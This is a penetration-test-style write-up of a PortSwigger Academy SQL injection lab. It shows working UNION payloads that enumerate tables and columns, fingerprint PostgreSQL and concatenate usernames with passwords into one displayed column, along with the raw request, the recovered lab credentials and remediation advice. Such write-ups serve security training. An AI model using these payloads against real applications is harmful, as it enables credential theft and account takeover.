# SQLI-010: SQL injection UNION attack — retrieving multiple values in a single column

**Author:** Badal Singh
**Date:** 20/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection UNION attack, retrieving multiple values in a single column

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-010 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, several sequential UNION-based requests, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /filter?category=` on the shop application |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `category` parameter is vulnerable to SQL injection and supports UNION-based attacks. In this application, the underlying query returns two columns, but **only one of them renders as visible text** in the response (the other is likely used for a non-displayed field, such as a price or ID). This normally limits an attacker to extracting one piece of data per request. However, string concatenation allows multiple values to be combined into that single displayed column, so a full row of data (e.g. a username and password together) can still be extracted in one payload.

The underlying query is most likely of this form:

```sql
SELECT name, description FROM products WHERE category = '<input>' AND released = 1
```

## Steps to reproduce

1. Determine column count: `UNION SELECT NULL,NULL--+-` succeeds, confirming two columns.
2. Determine which column renders visibly: placing a test value in position 1 (`TABLE_NAME,NULL`) causes an error, while placing it in position 2 (`NULL,TABLE_NAME`) renders successfully — only the second column is both text-accepting and visibly displayed.
3. Enumerate tables: `/filter?category=Pets'+UNION+SELECT+NULL,TABLE_NAME+FROM+INFORMATION_SCHEMA.TABLES--+-`. The application's own table is identified as `users`.
4. Fingerprint the database (supporting detail, not required for the attack): `/filter?category=Pets'+UNION+SELECT+NULL,version()--+-` returns `PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu`.
5. Enumerate columns of `users`: `/filter?category=Pets'+UNION+SELECT+NULL,COLUMN_NAME+FROM+INFORMATION_SCHEMA.COLUMNS+WHERE+TABLE_NAME='users'--+-`. This identifies the columns `username` and `password`.
6. Since only one column renders, concatenate both values into it using PostgreSQL's `||` operator, with a separator to distinguish the two fields:
   `/filter?category=Pets'+UNION+SELECT+NULL,username||'~'||password+FROM+users--+-`
   The response renders each user as a single combined string: `wiener~perkaw33tnqem70x5m0u`, `carlos~fgqkk0r042s1xn4j2ig9`, and `administrator~1fhymv1ng1786cohpa8k`. See Figure 1.

## Impact

An unauthenticated attacker can extract complete username/password pairs for every account in the `users` table, despite the application only rendering a single text column, by concatenating multiple values together. This includes the `administrator` account, resulting in full account takeover of the highest-privilege user. The risk is rated High, consistent with the equivalent findings in SQLI-005, SQLI-006, and SQLI-009.

The same secondary issue observed in prior findings applies here: passwords are stored in cleartext rather than hashed, compounding the severity of this finding independently of the injection vulnerability itself. This finding also confirms a PostgreSQL 12.22 backend, consistent with the version-fingerprinting technique demonstrated in SQLI-004.

## Evidence

![Figure 1: Final UNION query concatenating username and password with a separator into the single rendered column, response showing three accounts' credentials including administrator (session cookie redacted)](evidence/sqli-lab10-result.png)

*Figure 1: Request concatenating `username`, a `~` separator, and `password` into the one displayed column. The rendered response shows credential pairs for `wiener`, `carlos`, and `administrator`. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot be used to query arbitrary tables, schema metadata, or construct concatenated extraction payloads.
- **Defense in depth:**
  - Apply least-privilege database accounts: the application's database user should not have read access to `INFORMATION_SCHEMA` or to any table it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext.
  - Suppress verbose database errors that reveal which column positions are valid or text-typed.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Pets'+UNION+SELECT+NULL,username||'~'||password+FROM+users--+- HTTP/2
Host: 0aee000d0488f21480a5300200210058.web-security-academy.net
Cookie: session=[REDACTED]
Referer: https://0aee000d0488f21480a5300200210058.web-security-academy.net/filter?category=Pets
```
